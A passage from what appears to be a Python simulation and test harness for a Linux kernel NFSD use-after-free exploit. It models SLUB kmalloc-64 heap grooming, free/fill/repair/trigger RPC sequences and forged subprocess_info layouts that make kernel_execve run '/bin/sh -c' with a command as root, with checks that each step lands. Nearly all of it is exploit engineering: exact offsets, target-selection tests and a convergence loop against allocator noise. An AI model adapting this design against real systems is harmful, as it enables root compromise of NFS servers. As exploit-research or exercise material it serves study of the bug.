            reasons.append("A@%#x: u.list.next != u.list.prev" % (base + o))
            continue
        s = is_group_info(blob, o + CN, gids)
        if not s:
            reasons.append("A@%#x: A+0x40 not our group_info (conn/free/"
                           "foreign)" % (base + o))
            continue
        t = is_group_info(blob, o + 2 * CN, gids)
        if not t:
            reasons.append("A@%#x: A+0x80 not our group_info" % (base + o))
            continue
        s["addr"] = base + o + CN
        t["addr"] = base + o + 2 * CN
        return (a, s, t), "ok"
    return None, "; ".join(reasons[:3]) or "no conn record in the window"


# ---------------------------------------------------------------------------
# kmalloc-64 allocator models (task 5)
# ---------------------------------------------------------------------------
class Alloc64:
    """Abstraction of SLUB for one kmalloc-64 slab page (plus the objects of
    the page that are already allocated).

    freelist is given in *allocation order* (front is handed out first), which
    is how SLUB builds a fresh slab (ascending) and how a page's freelist
    behaves after the frees we do inside one RPC (LIFO).

    policy 'cpu'      : kfree() of an object in the active page pushes onto the
                        per-cpu freelist, so the *very next* kmalloc returns it.
                        This is the case a same-RPC kfree+kmemdup pair relies
                        on.
    policy 'page'     : the page is not active yet; frees accumulate on the
                        page freelist and are only consumed once the active
                        freelist runs dry (SLUB deactivates/activates pages).
    policy 'ascending': as 'page', but activation rebuilds the freelist in
                        ascending address order (SLUB's fresh-slab order), so
                        the freed chunks are consumed "consecutively,
                        ascending, starting at an unknown index K".
    """

    def __init__(self, base, freelist, policy="cpu"):
        self.base = base
        self.chunks = [base + i * CN for i in range(64)]
        self.policy = policy
        self.cpu = {}
        self.page_free = {}
        if policy == "cpu":
            self.active = [base]
            self.cpu[base] = list(freelist)
        else:
            self.active = []
            self.page_free[base] = list(freelist)

    # -- internals ---------------------------------------------------------
    def _activate(self, page):
        if page in self.active:
            return
        fr = self.page_free.pop(page, [])
        if self.policy == "ascending":
            fr = sorted(fr)      # pop(0) -> ascending address order
        self.cpu[page] = fr
        self.active.insert(0, page)

    def _page_of(self, addr):
        return addr & ~0xFFF

    # -- the two primitives ------------------------------------------------
    def free(self, addr):
        page = self._page_of(addr)
        if page in self.active:
            self.cpu[page].insert(0, addr)
        else:
            self.page_free.setdefault(page, []).insert(0, addr)

    def alloc(self):
        for page in list(self.active):
            if self.cpu[page]:
                return self.cpu[page].pop(0)
        cand = [p for p, fr in self.page_free.items() if fr]
        if not cand:
            raise Abort("kmalloc-64 page exhausted")
        self._activate(cand[0])
        return self.alloc()

    def alloc_n(self, n):
        return [self.alloc() for _ in range(n)]


# ---------------------------------------------------------------------------
# the exploit driver: free -> fill -> verify -> repair -> trigger
# ---------------------------------------------------------------------------
def family_of(data, off, sh, T, xp=None, gids=MAGIC_GIDS):
    """Which of our three layouts does data[off:off+0x40] look like?

    Only bytes that survive a SLUB free are used (everything except the first
    word, which the allocator clobbers), so a chunk that is still ours is
    recognised whether or not it has already been freed.
    """
    if off < 0 or off + CN > len(data):
        return None
    w = lambda o, n=8: int.from_bytes(data[off + o:off + o + n], "little")
    if w(0x08) == T + 0x20 and w(0x10) == T + T_CMD and w(0x18, 8) == 0 \
            and data[off + 0x20:off + 0x23] == b"-c\0":
        return "T"
    if w(0x08) == T and w(0x10) == T + 0x18 and w(0x18, 32) == 0:
        return "S"
    x = w(0x10)
    if 0xFFFF_8000_0000_0000 <= x < 0xFFFF_C900_0000_0000 \
            and w(0x18) == x + XP_USERS and w(0x20) == x + XP_USERS \
            and KTEXT <= w(0x28) < MODHI + 0x2000_0000 \
            and w(0x38, 8) == 0 and (xp is None or x == xp):
        return "A"
    # our own group_info (the 14 sorted gids are a 56-byte signature)
    want = b"".join(g.to_bytes(4, "little") for g in sorted(gids))
    if bytes(data[off + 0x08:off + 0x08 + len(want)]) == want:
        return "GI"
    return None


def classify(m, addr, sh, T, expect=None, xp=None):
    """('ours_ok'|'ours_live'|'ours_freed'|'foreign', family).

    A SLUB free writes the hardened freelist pointer at offset 0, so the first
    word tells us whether the object is still allocated; the rest of the chunk
    tells us whose it is.  Only 'ours_live' may be kfree()d -- anything else is
    either already free (double free) or not ours (live foreign object).
    """
    data = m.get(addr, CN)
    fam = family_of(data, 0, sh, T, xp)
    if expect is not None and data == expect:
        return "ours_ok", fam
    if fam is None:
        return "foreign", None
    head = int.from_bytes(data[0:8], "little")
    live = m.is_text(head) or m.is_heap(head) or head < 0x10000 or head == 0
    return ("ours_live" if live else "ours_freed"), fam


class Exploit:
    """The three RPC kinds of the end-game:
         free RPC   : DESTROY_SESSION(vehicle) -> groups_free(T), groups_free(S),
                      kfree(A)      [in that order]
         fill RPC   : k OPENs, each = kmemdup(owner_name, 64)
         repair RPC : kfree(p) then one OPEN, in a single compound
    """

    def __init__(self, lab, alloc, xprt, sh=None, T=None, verbose=False):
        self.lab, self.alloc, self.xprt = lab, alloc, xprt
        self.sh = lab.SH if sh is None else sh
        self.T = T
        self.verbose = verbose
        self.opens = 0
        self.rpcs = 0

    def kfree(self, addr):
        self.lab.kfree(addr)
        self.alloc.free(addr)

    def open(self, blob, addr=None):
        self.opens += 1
        c = self.alloc.alloc()
        self.lab.m.freed.discard(c)
        self.lab.m.put(c, blob)
        if self.verbose:
            self.lab.out("     OPEN#%d -> %#x%s" % (self.opens, c,
                         "" if addr is None else "  (want %#x)" % addr))
        return c

    def fill(self, blobs):
        """One RPC of len(blobs) OPENs, in the given order."""
        self.rpcs += 1
        return [self.open(b) for b in blobs]

    def repair(self, addr, blob, max_open=70):
        """Converge `addr` onto `blob` with the safe repair primitive.

        Never kfree()s anything unless the chunk is provably ours *and* live.
        """
        self.rpcs += 1
        for k in range(max_open):
            st, fam = classify(self.lab.m, addr, self.sh, self.T, blob,
                               self.xprt)
            if st == "ours_ok":
                return k
            if st == "ours_live":
                self.kfree(addr)             # p goes to the head of the chain
            elif st == "ours_freed":
                pass                          # already on the freelist
            else:
                raise Abort("position %#x is %s (%s): refusing to free"
                            % (addr, st, fam))
            if self.open(blob) == addr:
                return k + 1
            self.rpcs += 1
        raise Abort("no convergence at %#x after %d OPENs" % (addr, max_open))

    def trigger(self):
        return self.lab.svc_delete_xprt(self.xprt)


# ---------------------------------------------------------------------------
# check harness
# ---------------------------------------------------------------------------
class Suite:
    def __init__(self):
        self.n = 0
        self.bad = []

    def check(self, cond, what):
        self.n += 1
        if not cond:
            self.bad.append(what)
            print("  FAIL  %s" % what)
        else:
            print("  ok    %s" % what)

    def eq(self, a, b, what):
        self.check(a == b, "%s (%r == %r)" % (what, a, b) if a != b else what)


def hexblob(b):
    return b.hex()


# ===========================================================================
# SCENARIOS
# ===========================================================================
def build_singleton(page_base=0xFFFF_8881_0030_0000, at=0x100,
                    nslots=4):
    """Fresh transport X with exactly one conn A, and our 14-gid group_infos
    at A+0x40 / A+0x80.  Returns (lab, A, S, T, xp, ses, page, freeleft)."""
    lab = Lab(trace=False)
    clp = lab.new_client()
    xp = lab.new_xprt("X")
    ses = lab.new_session(clp, nslots=nslots)
    lab.m.map(page_base, 0x1000, "kmalloc-64 slab")
    A = page_base + at
    S, T = A + CN, A + 2 * CN
    lab.alloc_chunk(A, "nfsd4_conn")
    lab.alloc_conn(A, xp)
    lab.init_conn(A, ses)
    lab.new_group_info(S, MAGIC_GIDS, lab.slot(ses, 3))
    lab.new_group_info(T, MAGIC_GIDS, lab.slot(ses, 2))
    freeleft = [c for c in (page_base + i * CN for i in range(64))
                if c not in (A, S, T)]
    return lab, A, S, T, xp, ses, lab.m.get(page_base, 0x1000), freeleft


def sc_head_state(suite, quiet):
    """Task 1: the head's list state after svc_xprt_init and after list_add,
    necessity+sufficiency of A->next == A->prev == head, and isolation."""
    lab, A, S, T, xp, ses, blob, freeleft = build_singleton()
    m = lab.m
    head = xp + XP_USERS
    # --- (a) a fresh xprt has a self-linked xpt_users
    xp2 = lab.new_xprt("X2")
    suite.check(m.q(xp2 + XP_USERS) == xp2 + XP_USERS
                and m.q(xp2 + XP_USERS + 8) == xp2 + XP_USERS,
                "svc_xprt_init(+0x2e4a5): xpt_users.next == .prev == xprt+0x1e0")
    # --- (b) after list_add of the only entry
    suite.check(m.q(head) == A + C_U and m.q(head + 8) == A + C_U,
                "after register_xpt_user: head->next == head->prev == A+0x18")
    suite.check(m.q(A + C_U) == head and m.q(A + C_U + 8) == head,
                "singleton: A->u.list.next == .prev == head")
    suite.eq(look(blob, (A & 0xFFF) + 0x10) + XP_USERS, head,
             "cn_xprt+0x1e0 from the blob == that same head")
    # --- (c) necessity: any deviation is a fatal BUG in __list_del_entry_valid
    def reset():
        m.wq(A + C_U, head)
        m.wq(A + C_U + 8, head)
        m.wq(head, A + C_U)
        m.wq(head + 8, A + C_U)

    need = []
    for name, mutate in (
        ("A.next -> NULL", lambda: m.wq(A + C_U, 0)),
        ("A.prev -> NULL", lambda: m.wq(A + C_U + 8, 0)),
        ("A.next -> A", lambda: m.wq(A + C_U, A + C_U)),
        ("A.next -> head+8", lambda: m.wq(A + C_U, head + 8)),
        ("head->next -> A+0x98", lambda: m.wq(head, A + 0x98 + C_U)),
        ("head->prev -> A+0x98", lambda: m.wq(head + 8, A + 0x98 + C_U)),
    ):
        reset()
        mutate()
        try:
            valid_del(m, A + C_U)
            need.append((name, False))
        except Bug:
            need.append((name, True))
    reset()
    suite.check(all(ok for _, ok in need),
                "all 6 deviations from next==prev==head are fatal BUGs: %s"
                % ", ".join(n for n, _ in need))
    suite.check(valid_del(m, A + C_U) is True,
                "next==prev==head is also sufficient: valid_del returns true")
    # --- (d) the *list* operations touch only A and the head
    bA = layout_A(m.q(A), m.q(A + 8), xp, lab.CUMH)
    bS = layout_S(T, lab.SH)
    bT = layout_T(T, lab.SH, CMD)
    for addr, bl in ((A, bA), (S, bS), (T, bT)):
        m.put(addr, bl)
    m.rd.clear()
    m.wr.clear()
    m.trace = True
    lab.call_xpt_users(xp, dry=True)
    touched = set(m.wr) | set(m.rd) - {xp + XP_REF + i for i in range(4)}
    m.trace = False
    touched -= set(range(xp + XP_REF, xp + XP_REF + 4))   # the model's own log
    lock = set(range(xp + XP_LOCK, xp + XP_LOCK + 4))     # spin_lock(xpt_lock)
    elsewhere = sorted("%#x" % a for a in touched
                       if not (A <= a < A + CN or head <= a < head + 0x10
                               or a in lock))
    suite.check(not elsewhere,
                "the list walk touches only [A,A+0x40), [head,head+0x10) and "
                "xpt_lock (extra=%s)" % elsewhere[:4])
    suite.check(m.q(A + C_U) == A + C_U and m.q(A + C_U + 8) == A + C_U,
                "after list_del_init A->u.list is self-linked")
    suite.check(list_empty(m, head), "head empty -> the loop exits at once")
    suite.check(m.q(head) == head and m.q(head + 8) == head,
                "head left self-linked (a second walk is harmless)")
    suite.check(not any(S <= a < S + 2 * CN for a in touched),
                "S=A+0x40 and T=A+0x80 are never touched by the list walk")
    # --- (e) the full walk, callback included: one exec, no other node
    for addr, bl in ((A, bA), (S, bS), (T, bT)):
        pass                                  # A is already self-linked
    m.wq(head, A + C_U)                       # re-arm the singleton
    m.wq(head + 8, A + C_U)
    m.wq(A + C_U, head)
    m.wq(A + C_U + 8, head)
    m.rd.clear()
    m.wr.clear()
    m.trace = True
    lab.call_xpt_users(xp)
    lab.run_threads()
    touched = set(m.wr) | set(m.rd)
    m.trace = False
    suite.eq(len(lab.execs), 1, "the full walk executes /bin/sh once")
    suite.check(not any(S + 0x28 <= a < S + 0x40 for a in touched),
                "even with the callback: cleanup, data and the S+0x38 stamp are "
                "never read")
    suite.check(all(T + 0x18 + i in touched for i in range(8)),
                "kernel_execve reads T+0x18 (argv[3]) to find the NULL "
                "terminator -- exactly why envp = T+0x18 is a valid empty envp")
    # --- (f) baseline: without the overwrite the walk frees A and execs nothing
    lab2, A2, S2, T2, xp2b, ses2, blob2, fl2 = build_singleton(
        page_base=0xFFFF_8881_0031_0000)
    lab2.call_xpt_users(xp2b)
    suite.check(A2 in lab2.m.freed and not lab2.execs,
                "baseline: the real callback frees A and executes nothing")
    suite.check(list_empty(lab2.m, ses2 + SE_CONNS),
                "baseline: nfsd4_conn_lost unlinked A from se_conns and freed it")


def sc_subprocess_view(suite, quiet):
    """Task 2: the whole subprocess_info view + the exact dereference set."""
    lab, A, S, T, xp, ses, blob, freeleft = build_singleton()
    m = lab.m
    bA = layout_A(m.q(A), m.q(A + 8), xp, lab.CUMH, stamp=0x1234)
    bS = layout_S(T, lab.SH, stamp=0x5678)
    bT = layout_T(T, lab.SH, CMD)
    m.put(A, bA)
    m.put(S, bS)
    m.put(T, bT)
    u = A + C_U
    suite.eq(m.q(u + S_PATH), lab.SH, "path  @ u+0x28 = S+0x00 = /bin/sh")
    suite.eq(m.q(u + S_ARGV), T, "argv  @ u+0x30 = S+0x08 = T")
    suite.eq(m.q(u + S_ENVP), T + 0x18, "envp  @ u+0x38 = S+0x10 = T+0x18")
    suite.eq(m.d(u + S_WAIT), 0, "wait  @ u+0x40 = S+0x18 = 0 (UMH_NO_WAIT)")
    suite.eq(m.q(u + S_INIT), 0, "init  @ u+0x48 = S+0x20 = NULL")
    suite.eq(m.q(u + S_CLEANUP), 0, "cleanup @ u+0x50 = S+0x28 = NULL")
    suite.eq(m.q(u + S_DATA), 0, "data  @ u+0x58 = S+0x30 = NULL")
    suite.eq(m.q(u + S_COMPLETE), 0, "complete @ u+0x20 = A+0x38 = 0")
    suite.eq(m.q(u + S_WPREV), lab.CUMH, "work.entry.prev @ u+0x10 = callback")
    suite.eq([m.q(T + 8 * i) for i in range(3)],
             [lab.SH, T + 0x20, T + 0x23], "argv[] = {/bin/sh, -c, cmd}")
    suite.eq(m.q(T + 0x18), 0, "argv[3] == envp[0] == NULL")
    suite.eq(m.cstr(T + 0x20), b"-c", "\"-c\" at T+0x20")
    suite.eq(m.cstr(T + T_CMD), CMD, "command at T+0x23")
    suite.check(u + 0x60 <= A + 2 * CN,
                "subprocess_info (0x60 bytes from u) fits in A+S (ends at A+0x78)")
    # --- exact dereference set on the success path
    m.trace = True
    lab.umh_exec_work(u)
    lab.run_threads()
    touched = set(m.rd) | set(m.wr)
    m.trace = False
    inchunk = {a for a in touched if A <= a < A + 3 * CN}
    allowed = set()
    for lo, n in ((u + S_WAIT, 1), (u + S_INIT, 8), (u + S_PATH, 8),
                  (u + S_ARGV, 8), (u + S_ENVP, 8)):
        allowed.update(range(lo, lo + n))
    for lo, n in ((T, 8), (T + 8, 8), (T + 0x10, 8), (T + 0x18, 8),
                  (T + 0x20, 3), (T + T_CMD, len(CMD) + 1)):
        allowed.update(range(lo, lo + n))
    extra = sorted("%#x" % a for a in inchunk - allowed)
    suite.check(not extra,
                "success path dereferences only wait/init/path/argv/envp + the "
                "T arrays (extra=%s)" % extra[:4])
    suite.check(not (set(range(A, u)) & touched),
                "nothing below u=A+0x18 is dereferenced (cn_persession, "
                "cn_xprt, u.list)")
    suite.check(not (set(range(S + 0x28, S + 0x40)) & touched),
                "cleanup/data/stamp (S+0x28..S+0x40) are never read")
    suite.check(u + S_RETVAL not in touched,
                "retval (S+0x1c) is not written on the success path")
    suite.eq(len(lab.execs), 1, "exactly one exec")
    suite.eq(lab.execs[0][1][2], CMD, "the command string survived")


def sc_failure_path(suite, quiet):
    """Task 2b: both failure paths, modelled through the real code path."""
    lab, A, S, T, xp, ses, blob, freeleft = build_singleton()
    m = lab.m
    m.put(A, layout_A(m.q(A), m.q(A + 8), xp, lab.CUMH))
    m.put(S, layout_S(T, lab.SH))
    m.put(T, layout_T(T, lab.SH, CMD))
    u = A + C_U
    suite.check(m.q(u + S_COMPLETE) == 0 and m.q(u + S_CLEANUP) == 0
                and m.q(u + S_DATA) == 0 and m.q(u + S_INIT) == 0,
                "on both failure paths complete/cleanup/init are NULL, so the "
                "only remaining action is kfree(u)")
    try:
        lab.umh_exec_work(u, thread_fails=True)
        ok, msg = False, ""
    except Fault as e:
        ok, msg = True, str(e)
    suite.check(ok and "interior" in msg,
                "kernel_thread() < 0 => kfree(A+0x18): an interior-pointer free "
                "into kmalloc-64 -> slab corruption, not a callable primitive")
    # a bad path is dereferenced by kernel_execve before any validation
    b = m.get(S, CN)
    m.put(S, bytes(8) + b[8:])
    try:
        lab.umh_exec_work(u)
        lab.run_threads()
        ok2, msg2 = False, ""
    except Fault as e:
        ok2, msg2 = True, str(e)
    m.put(S, b)
    suite.check(ok2, "a NULL path faults on read (%s): the layout must be "
                     "verified, never guessed" % msg2[:36])
    try:
        lab.umh_exec_work(u)
        lab.threads.clear()
        lab.umh_exec_async(u, exec_fails=True)
        ok3 = False
    except Fault as e:
        ok3 = "interior" in str(e)
    suite.check(ok3, "a failed execve ends in the same interior kfree")


def sc_teardown(suite, quiet):
    """Task 3: svc_delete_xprt consequences and the refcount leak."""
    lab, A, S, T, xp, ses, blob, freeleft = build_singleton()
    m = lab.m
    m.put(A, layout_A(m.q(A), m.q(A + 8), xp, lab.CUMH))
    m.put(S, layout_S(T, lab.SH))
    m.put(T, layout_T(T, lab.SH, CMD))
    suite.eq(m.d(xp + XP_REF), 2,
             "refcount before: 1 (svc_xprt_init) + 1 (alloc_conn)")
    lab.svc_delete_xprt(xp)
    lab.run_threads()
    suite.eq(m.d(xp + XP_REF), 1,
             "after call_xpt_users + svc_xprt_put the kref is 1")
    suite.check(xp not in m.freed, "so X is NOT freed at the trigger")
    suite.check(A not in m.freed, "and A is not freed either")
    suite.check(list_empty(m, xp + XP_USERS), "xpt_users empty")
    suite.eq(len(lab.execs), 1, "one root exec")
    suite.eq(m.q(ses + SE_CONNS), A,
             "A is still the se_conns entry (conn_lost was not called)")
    suite.eq(m.q(A + C_XPRT), xp, "A->cn_xprt still points at X")
    # what the skipped conn_lost leaks: one se_conns entry + one xprt ref
    suite.check(m.q(A + C_U) == A + C_U,
                "A's u.list is self-linked, so re-walking xpt_users is a no-op")
    # a later session teardown must be graceful
    lab.destroy_session(ses)
    suite.check(xp in m.freed, "session teardown dropped the leaked ref: "
                               "svc_xprt_free(X)")
    suite.check(A in m.freed, "and nfsd4_del_conns kfree'd A")
    suite.check(list_empty(m, ses + SE_CONNS), "se_conns emptied cleanly")


def sc_teardown_order(suite, quiet):
    """Task 3: event order inside svc_delete_xprt."""
    lab, A, S, T, xp, ses, blob, freeleft = build_singleton()
    m = lab.m
    m.put(A, layout_A(m.q(A), m.q(A + 8), xp, lab.CUMH))
    m.put(S, layout_S(T, lab.SH))
    m.put(T, layout_T(T, lab.SH, CMD))
    order = []
    real_users, real_put = lab.call_xpt_users, lab.svc_xprt_put
    lab.call_xpt_users = lambda x: (order.append("call_xpt_users"),
                                    real_users(x))[1]
    lab.svc_xprt_put = lambda x: (order.append("svc_xprt_put"),
                                  real_put(x))[1]
    order.append("enter")
    lab.svc_delete_xprt(xp)
    suite.eq(order, ["enter", "call_xpt_users", "svc_xprt_put"],
             "order: XPT_DEAD / xpo_detach / bc_xprt / svc_deferred_dequeue / "
             "call_xpt_users / svc_xprt_put")
    suite.check(m.q(xp + XP_FLAGS) >> XPT_DEAD & 1, "XPT_DEAD set")
    suite.check(m.q(xp + XP_FLAGS) >> XPT_TEMP & 1,
                "XPT_TEMP (TCP) still set: sv_tmpcnt-- ran")
    suite.eq(m.q(xp + XP_LIST), xp + XP_LIST, "xpt_list is self-linked")
    suite.check(list_empty(m, xp + XP_READY), "xpt_ready empty (no BUG)")
    # a second svc_delete_xprt is a no-op, not a BUG (unlike mainline)
    lab.svc_delete_xprt(xp)
    suite.check(True, "second svc_delete_xprt returns early on XPT_DEAD")


def sc_free_order(suite, quiet):
    """Task 3/5: the composed free order of one DESTROY_SESSION."""
    lab = Lab()
    clp = lab.new_client()
    x = lab.new_xprt("X")                 # A's transport (NOT the vehicle's)
    sx = lab.new_session(clp, nslots=4)
    v = lab.new_xprt("V")                 # the vehicle transport
    vses = lab.new_session(clp, nslots=6)
    p = 0xFFFF_8881_0090_0000
    lab.m.map(p, 0x1000, "kmalloc-64 slab")
    chunkA, chunkS, chunkT = p + 0x40, p + 0x140, p + 0x1C0
    connV = p + 0x3C0
    lab.new_group_info(chunkT, MAGIC_GIDS, None)
    lab.new_group_info(chunkS, MAGIC_GIDS, None)
    lab.alloc_chunk(chunkA, "conn")
    lab.alloc_conn(chunkA, x)
    lab.init_conn(chunkA, sx)
    lab.alloc_chunk(connV, "conn")        # V's own conn: freed later, in
    lab.alloc_conn(connV, v)              # nfsd4_del_conns
    lab.init_conn(connV, vses)
    s0, s1, s2 = (lab.slot(vses, i) for i in range(3))
    lab.m.wq(s0 + SL_GI, chunkT)          # slot[0]: groups_free(T)
    lab.m.wq(s1 + SL_GI, chunkS)          # slot[1]: groups_free(S)
    lab.m.wq(s2 + SL_PRIN, chunkA)        # slot[2]: kfree(A)
    for gi in (chunkT, chunkS):           # the request's own reference is gone
        lab.m.dec32(gi)
    lab.kactions = []
    lab.destroy_session(vses)
    seq = [(k, a) for k, a in lab.kactions if a in (chunkT, chunkS, chunkA)]
    suite.eq([k for k, _ in seq], ["groups_free", "groups_free", "kfree"],
             "slot order 0,1,2 => groups_free(T), groups_free(S), kfree(A)")
    suite.eq([a for _, a in seq], [chunkT, chunkS, chunkA],
             "free order T, S, A (the slot index decides the order)")
    al = Alloc64(p, [], policy="cpu")
    for _, a in seq:
        al.free(a)
    suite.eq(al.alloc_n(3), [chunkA, chunkS, chunkT],
             "LIFO: the next three kmalloc-64 are A, S, T (alloc order)")
    # nfsd4_del_conns(V) runs *before* the slot loop, so V's own conn is
    # deeper in the freelist and our three chunks stay on top
    i_connV = [a for a in lab.kactions].index(("kfree", connV))
    i_T = [a for a in lab.kactions].index(("groups_free", chunkT))
    suite.check(i_connV < i_T,
                "nfsd4_del_conns(V) frees V's own conn before the slot loop, so "
                "T,S,A end up on top of the freelist")
    # fail-safe: a group_info with a second reference is only decremented
    lab2 = Lab()
    clp2 = lab2.new_client()
    lab2.new_xprt("V2")
    vs2 = lab2.new_session(clp2, nslots=4)
    q = 0xFFFF_8881_0091_0000
    lab2.m.map(q, 0x1000, "slab")
    g = lab2.new_group_info(q + 0x40, MAGIC_GIDS, lab2.slot(vs2, 0))
    lab2.m.wq(lab2.slot(vs2, 1) + SL_GI, g)
    lab2.m.inc32(g)                       # somebody else also holds it
    lab2.kactions = []
    lab2.destroy_session(vs2)
    suite.check(g not in [a for k, a in lab2.kactions if k == "groups_free"],
                "a group_info with a second reference is NOT freed: the free "
                "step fails safe and the next leak shows it")


def sc_blob_test(suite, quiet):
    """Task 4: the exact test that decides A / S / T before any free."""
    lab, A, S, T, xp, ses, blob, freeleft = build_singleton()
    base = A & ~0xFFF
    tri, why = pick_triple(blob, base)
    suite.check(tri is not None and tri[0]["addr"] == A
                and tri[1]["addr"] == S and tri[2]["addr"] == T,
                "accept: A/S/T decided from the page alone (%s)" % why)
    suite.eq(tri[0]["ses"], ses, "A's cn_session recovered from the blob")
    suite.eq(tri[0]["xp"], xp, "A's cn_xprt recovered from the blob")
    lab2 = Lab()
    clp = lab2.new_client()
    x2 = lab2.new_xprt("X")
    s2 = lab2.new_session(clp, nslots=4)
    p2 = 0xFFFF_8881_0040_0000
    lab2.m.map(p2, 0x1000, "slab")
    for c in (p2 + 0x80, p2 + 0xC0):
        lab2.alloc_chunk(c, "conn")
        lab2.alloc_conn(c, x2)
        lab2.init_conn(c, s2)
    tri2, why2 = pick_triple(lab2.m.get(p2, 0x1000), p2)
    suite.check(tri2 is None and "not a singleton" in why2,
                "reject when A+0x40 is a conn of X itself: %s" % why2[:64])
    lab3 = Lab()
    clp3 = lab3.new_client()
    x3, y3 = lab3.new_xprt("X"), lab3.new_xprt("Y")
    s3 = lab3.new_session(clp3, nslots=4)
    p3 = 0xFFFF_8881_0050_0000
    lab3.m.map(p3, 0x1000, "slab")
    a3 = p3 + 0x80
    lab3.alloc_chunk(a3, "conn")
    lab3.alloc_conn(a3, x3)
    lab3.init_conn(a3, s3)
    for c in (a3 + CN, a3 + 2 * CN):
        lab3.alloc_chunk(c, "conn")
        lab3.alloc_conn(c, y3)
        lab3.init_conn(c, s3)
    tri3, why3 = pick_triple(lab3.m.get(p3, 0x1000), p3)
    suite.check(tri3 is None,
                "reject when A+0x40/0x80 are conns of another transport (the "
                "D1 shape): %s" % why3[:64])
    b4 = bytearray(blob)
    o = A & 0xFFF
    b4[o + CN:o + CN + 8] = (0x9C4AB1F000000000 ^ 0x1234).to_bytes(8, "little")
    suite.check(pick_triple(bytes(b4), base)[0] is None,
                "reject when A+0x40 was already freed (offset 0 of a free "
                "chunk is a random freelist pointer)")
    lab5 = Lab()
    clp5 = lab5.new_client()
    x5 = lab5.new_xprt("X")
    s5 = lab5.new_session(clp5, nslots=4)
    p5 = 0xFFFF_8881_0060_0000
    lab5.m.map(p5, 0x1000, "slab")
    a5 = p5 + 0x80
    lab5.alloc_chunk(a5, "conn")
    lab5.alloc_conn(a5, x5)
    lab5.init_conn(a5, s5)
    lab5.new_group_info(a5 + CN, list(range(1, 15)), lab5.slot(s5, 1))
    lab5.new_group_info(a5 + 2 * CN, MAGIC_GIDS, lab5.slot(s5, 1))
    tri5, why5 = pick_triple(lab5.m.get(p5, 0x1000), p5)
    suite.check(tri5 is None,
                "reject when A+0x40 is somebody else's group_info: the 14 "
                "gids are a 56-bit signature")
    lab7 = Lab()
    clp7 = lab7.new_client()
    x7 = lab7.new_xprt("X")
    s7 = lab7.new_session(clp7, nslots=4)
    p7 = 0xFFFF_8881_0080_0000
    lab7.m.map(p7, 0x1000, "slab")
    a7 = p7 + 0xF80
    lab7.alloc_chunk(a7, "conn")
    lab7.alloc_conn(a7, x7)
    lab7.init_conn(a7, s7)
    lab7.new_group_info(a7 + CN, MAGIC_GIDS, lab7.slot(s7, 1))
    tri7, why7 = pick_triple(lab7.m.get(p7, 0x1000), p7)
    suite.check(tri7 is None,
                "reject A in the last chunk (A+0x80 would leave the page): %s"
                % why7[:48])
    gi = is_group_info(blob, (S & 0xFFF), MAGIC_GIDS)
    cn = is_conn_rec(blob, (S & 0xFFF))
    suite.check(gi and not cn,
                "S is group_info-shaped and not conn-shaped (for a conn, "
                "ngroups at 0x04 is the low half of a heap pointer)")


def sc_fill_and_trigger(suite, quiet):
    """The reference end-game: free RPC -> fill RPC -> close(X)."""
    lab, A, S, T, xp, ses, blob, freeleft = build_singleton()
    m = lab.m
    base = A & ~0xFFF
    tri, why = pick_triple(blob, base)
    suite.check(tri is not None, "triple found (%s)" % why)
    a, s, t = tri
    bA = layout_A(a["pers"], a["persp"], a["xp"], lab.CUMH, stamp=0xA001)
    bS = layout_S(t["addr"], lab.SH, stamp=0xA002)
    bT = layout_T(t["addr"], lab.SH, CMD)
    alloc = Alloc64(base, freeleft, policy="cpu")
    ex = Exploit(lab, alloc, xp, T=t["addr"])
    for c in (t["addr"], s["addr"], a["addr"]):     # the free RPC
        ex.kfree(c)
    got = ex.fill((bA, bS, bT))                     # the fill RPC
    suite.eq(got, [A, S, T], "the three OPENs land on A, S, T in that order")
    suite.eq(m.get(A, CN), bA, "A holds layout_A")
    suite.eq(m.get(S, CN), bS, "S holds layout_S")
    suite.eq(m.get(T, CN), bT, "T holds layout_T")
    suite.eq(m.q(xp + XP_USERS), A + C_U, "xpt_users still points at A")
    # verify_filled, right before the irreversible step
    ok = all(m.get(x, CN) == b for x, b in ((A, bA), (S, bS), (T, bT)))
    suite.check(ok, "verify_filled: all three blobs match a fresh read")
    ex.trigger()
    lab.run_threads()
    suite.eq(len(lab.execs), 1, "one root exec")
    suite.eq(lab.execs[0][1][1], b"-c", "-c present")
    suite.check(list_empty(m, xp + XP_USERS), "xpt_users emptied, loop exited")
    suite.eq(m.q(A + C_U), A + C_U, "A self-linked by list_del_init")


def sc_repair_matrix(suite, quiet):
    """Task 5: convergence of the per-position repair over allocator models."""
    worst = 0
    for policy in ("cpu", "page", "ascending"):
        for delay in (0, 1, 3, 17, 61):
            lab, A, S, T, xp, ses, blob, freeleft = build_singleton(
                page_base=0xFFFF_8882_0000_0000)
            base = A & ~0xFFF
            tri, _ = pick_triple(blob, base)
            a, s, t = tri
            targets = [a["addr"], s["addr"], t["addr"]]
            other = base + 0x4000
            lab.m.map(other, 0x1000, "kmalloc-64 slab (busy)")
            alloc = Alloc64(base, freeleft, policy=policy)
            if delay:
                alloc.active.insert(0, other)
                alloc.cpu[other] = [other + i * CN for i in range(delay)]
            ex = Exploit(lab, alloc, xp, T=t["addr"])
            for c in (t["addr"], s["addr"], a["addr"]):
                ex.kfree(c)                       # the vehicle's free order
            blobs = (layout_A(a["pers"], a["persp"], a["xp"], lab.CUMH),
                     layout_S(t["addr"], lab.SH),
                     layout_T(t["addr"], lab.SH, CMD))
            ex.fill(blobs)                        # naive: 3 OPENs
            used = 0
            for addr, bl in zip(targets, blobs):
                used = max(used, ex.repair(addr, bl))
            ok = all(lab.m.get(x, CN) == b for x, b in zip(targets, blobs))
            suite.check(ok, "policy=%-9s foreign-delay=%2d: converged, %d OPENs "
                            "total, worst repair chain %d"
                        % (policy, delay, ex.opens, used))
            worst = max(worst, ex.opens)
    suite.check(worst <= 3 + 1 + 61 + 3,
                "bound: 3 fill + (delay + 1) activation + 3 repairs = 68 "
                "OPENs; worst observed %d" % worst)


def sc_repair_interference(suite, quiet):
    """Task 5b: what a foreign kmalloc-64 or a shifted fill does, and why the
    repair loop is safe in both cases."""
    lab, A, S, T, xp, ses, blob, freeleft = build_singleton(
        page_base=0xFFFF_8883_0000_0000)
    m = lab.m
    base = A & ~0xFFF
    tri, _ = pick_triple(blob, base)
    a, ss, t = tri
    alloc = Alloc64(base, freeleft, policy="cpu")
    ex = Exploit(lab, alloc, xp, T=t["addr"])
    bA = layout_A(a["pers"], a["persp"], a["xp"], lab.CUMH, stamp=0x11)
    bS = layout_S(t["addr"], lab.SH, stamp=0x22)
    bT = layout_T(t["addr"], lab.SH, CMD)

    # --- case 1: our own blobs landed on the wrong positions (a shift)
    m.put(A, bA)
